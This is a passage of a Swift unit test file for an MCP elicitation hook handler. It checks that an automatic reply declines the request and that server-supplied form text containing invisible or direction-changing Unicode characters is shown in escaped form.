        XCTAssertEqual(AskAutoAnswer.reply(.allow, payload: payload),
                       Data(#"{"hookSpecificOutput":{"action":"decline","hookEventName":"Elicitation"}}"#.utf8))
    }

    func testFormTextIsShownSafely() throws {
        let payload = try elicitation(["t": ["type": "string", "title": "Ti\u{202E}tle"]]) {
            $0["message"] = "Fill\u{0007} in"
            $0["mcp_server_name"] = "li\u{200B}near"
        }
        guard case .form(let f)? = HeldAskCard.request(payload: payload) else { return XCTFail("not a form") }
        XCTAssertEqual(f.server, "li\\u{200B}near")
        XCTAssertEqual(f.message, "Fill\\u{7} in")
        XCTAssertEqual(f.fields[0].label, "Ti\\u{202E}tle")
        XCTAssertEqual(f.fields[0].replyKey, "t", "the key goes back as the server sent it")
    }
}
